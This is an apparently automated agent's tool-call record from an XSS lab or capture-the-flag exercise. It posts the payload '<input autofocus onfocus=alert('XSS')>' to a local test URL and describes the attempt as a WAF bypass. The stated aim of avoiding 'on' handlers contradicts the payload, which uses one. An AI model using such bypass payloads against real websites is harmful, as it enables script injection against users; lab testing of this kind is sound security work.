# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试不含on前缀的XSS触发向量绕过WAF

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test autofocus+focus event without on* prefix","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"alert","method":"POST","post-params":"solution=\u003cinput autofocus onfocus=alert('XSS')\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试不含on前缀的XSS触发向量绕过WAF","identifier":"xss_waf_bypass_non_on_events","next_movements":[{"id":"xss_alternative_tag","op":"doing"},{"id":"xss_bypass_attempt","op":"doing"}]}
```

